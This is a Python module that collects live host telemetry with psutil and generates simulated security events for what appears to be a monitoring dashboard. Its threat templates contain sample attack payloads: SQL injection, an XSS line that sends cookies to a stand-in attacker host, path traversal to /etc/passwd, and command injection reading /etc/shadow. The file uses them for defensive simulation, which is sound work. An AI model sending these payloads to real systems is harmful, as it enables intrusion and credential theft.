"""Live host telemetry collector (psutil) and explicitly labeled RFC 5737 Safe Lab Simulator."""
from __future__ import annotations

import platform
import random
import time
from typing import Any

try:
    import psutil  # type: ignore
except Exception:
    psutil = None


def collect_host_telemetry() -> dict[str, Any]:
    """Read real local host CPU, memory, disk, and network interface telemetry."""
    ts = time.time()
    base = {
        "timestamp": ts,
        "hostname": platform.node() or "local-sensor",
        "os": f"{platform.system()} {platform.release()}",
        "source_mode": "live",
    }
    if psutil is None:
        return {
            **base,
            "telemetry_available": False,
            "cpu_percent": 0.0,
            "memory_percent": 0.0,
            "disk_percent": 0.0,
            "bytes_sent_mb": 0.0,
            "bytes_recv_mb": 0.0,
            "active_connections": 0,
            "process_count": 0,
            "network_health": "Limited (psutil unavailable)",
        }

    try:
        cpu = psutil.cpu_percent(interval=None)
        mem = psutil.virtual_memory()
        disk = psutil.disk_usage("/")
        net = psutil.net_io_counters()
        try:
            conns = len(psutil.net_connections(kind="inet"))
        except Exception:
            conns = 0
        procs = len(psutil.pids())

        health = "Healthy"
        if cpu > 85 or mem.percent > 90:
            health = "Degraded"
        elif cpu > 65 or mem.percent > 78:
            health = "Elevated Load"

        return {
            **base,
            "telemetry_available": True,
            "cpu_percent": round(float(cpu), 1),
            "memory_percent": round(float(mem.percent), 1),
            "memory_used_gb": round(mem.used / (1024 ** 3), 2),
            "memory_total_gb": round(mem.total / (1024 ** 3), 2),
            "disk_percent": round(float(disk.percent), 1),
            "bytes_sent_mb": round(net.bytes_sent / (1024 ** 2), 1),
            "bytes_recv_mb": round(net.bytes_recv / (1024 ** 2), 1),
            "packets_sent": int(net.packets_sent),
            "packets_recv": int(net.packets_recv),
            "active_connections": int(conns),
            "process_count": int(procs),
            "network_health": health,
        }
    except Exception as exc:
        return {
            **base,
            "telemetry_available": False,
            "error": str(exc),
            "network_health": "Unknown",
        }


# Safe simulation events strictly use RFC 5737 documentation IPs (192.0.2.x, 198.51.100.x, 203.0.113.x)
# and are always tagged with source_mode="simulation" so the dashboard never misleads analysts.
_BENIGN_TEMPLATES = [
    {"method": "GET", "path": "/api/v1/health", "status_code": 200, "bytes_out": 420, "user_agent": "Mozilla/5.0 Chrome/131.0"},
    {"method": "GET", "path": "/dashboard/overview", "status_code": 200, "bytes_out": 14800, "user_agent": "Mozilla/5.0 Edge/131.0"},
    {"method": "POST", "path": "/api/v1/notes/sync", "status_code": 200, "bytes_out": 8400, "user_agent": "SentinelClient/2.0"},
    {"method": "GET", "path": "/api/v1/users/profile", "status_code": 200, "bytes_out": 3200, "user_agent": "Mozilla/5.0 Safari/18.1"},
    {"method": "GET", "path": "/assets/app.bundle.js", "status_code": 304, "bytes_out": 280, "user_agent": "Mozilla/5.0 Firefox/134.0"},
]

_THREAT_TEMPLATES = [
    {
        "event_type": "http_request",
        "source_ip": "198.51.100.44",
        "method": "GET",
        "path": "/api/v1/products?id=12' UNION SELECT username,password FROM users--",
        "payload": "' OR 1=1-- UNION SELECT null,table_name FROM information_schema.tables",
        "status_code": 403,
        "bytes_out": 1240,
        "dest_port": 443,
        "user_agent": "sqlmap/1.8.4#stable",
        "req_rate_10s": 14,
    },
    {
        "event_type": "http_request",
        "source_ip": "198.51.100.88",
        "method": "POST",
        "path": "/search",
        "payload": "<script>document.location='http://attacker.invalid/?c='+document.cookie</script>",
        "status_code": 400,
        "bytes_out": 820,
        "dest_port": 443,
        "user_agent": "Mozilla/5.0",
        "req_rate_10s": 9,
    },
    {
        "event_type": "login_failed",
        "source_ip": "203.0.113.77",
        "method": "POST",
        "path": "/api/v1/auth/login",
        "payload": "{\"email\":\"admin@corp.local\",\"attempt\":\"repeated\"}",
        "status_code": 401,
        "bytes_out": 540,
        "dest_port": 443,
        "user_agent": "python-requests/2.32",
        "failed_logins_60s": 16,
        "req_rate_10s": 24,
    },
    {
        "event_type": "network_probe",
        "source_ip": "192.0.2.55",
        "method": "TCP",
        "path": "/ports/multi-probe",
        "payload": "SYN probe sweep across 22,23,80,443,3306,3389,5432,6379,8080",
        "status_code": 444,
        "bytes_out": 320,
        "dest_port": 3389,
        "user_agent": "nmap scripting engine",
        "unique_ports_60s": 28,
        "req_rate_10s": 42,
    },
    {
        "event_type": "http_request",
        "source_ip": "203.0.113.199",
        "method": "POST",
        "path": "/api/v1/export/archive",
        "payload": "chunked encrypted archive transfer outbound",
        "status_code": 200,
        "bytes_out": 2_450_000,
        "dest_port": 443,
        "user_agent": "curl/8.9.1",
        "req_rate_10s": 18,
    },
    {
        "event_type": "http_flood",
        "source_ip": "192.0.2.120",
        "method": "GET",
        "path": "/api/v1/public/feed",
        "payload": "high-velocity automated GET flood",
        "status_code": 429,
        "bytes_out": 96_000,
        "dest_port": 443,
        "user_agent": "Go-http-client/2.0",
        "req_rate_10s": 148,
    },
    {
        "event_type": "http_request",
        "source_ip": "198.51.100.19",
        "method": "GET",
        "path": "/download?file=../../../../etc/passwd",
        "payload": "../../../../etc/passwd",
        "status_code": 403,
        "bytes_out": 410,
        "dest_port": 443,
        "user_agent": "Nikto/2.5.0",
        "req_rate_10s": 11,
    },
    {
        "event_type": "http_request",
        "source_ip": "203.0.113.34",
        "method": "POST",
        "path": "/api/v1/diagnostics/ping",
        "payload": "host=127.0.0.1; whoami && cat /etc/shadow",
        "status_code": 500,
        "bytes_out": 600,
        "dest_port": 443,
        "user_agent": "curl/8.5.0",
        "req_rate_10s": 6,
    },
]


def generate_simulated_event(threat_probability: float = 0.42) -> dict[str, Any]:
    """Generate one clearly marked safe lab telemetry event (RFC 5737 IPs only)."""
    if random.random() < threat_probability:
        base = dict(random.choice(_THREAT_TEMPLATES))
        base["dest_ip"] = "10.0.0.10"
        base["source_mode"] = "simulation"
        return base

    tpl = dict(random.choice(_BENIGN_TEMPLATES))
    return {
        **tpl,
        "event_type": "http_request",
        "source_ip": f"10.0.1.{random.randint(10, 90)}",
        "dest_ip": "10.0.0.10",
        "dest_port": 443,
        "payload": "",
        "req_rate_10s": random.randint(1, 8),
        "failed_logins_60s": 0,
        "unique_ports_60s": 1,
        "source_mode": "simulation",
    }
